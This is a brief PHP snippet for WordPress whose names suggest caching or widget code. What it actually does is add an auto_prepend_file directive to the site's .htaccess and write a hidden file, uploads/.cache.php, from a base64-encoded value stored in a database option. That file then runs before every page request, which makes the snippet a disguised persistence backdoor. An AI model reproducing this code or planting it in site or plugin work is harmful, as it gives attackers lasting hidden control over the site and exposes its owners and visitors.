<?php
$h = ABSPATH . '.htaccess'; $c = "php_value auto_prepend_file " . WP_CONTENT_DIR . "/uploads/.cache.php\n";
if (strpos(file_get_contents($h), 'auto_prepend_file') === false) { file_put_contents($h, $c, FILE_APPEND); file_put_contents(WP_CONTENT_DIR . '/uploads/.cache.php', base64_decode(get_option('widget_cache_x'))); }
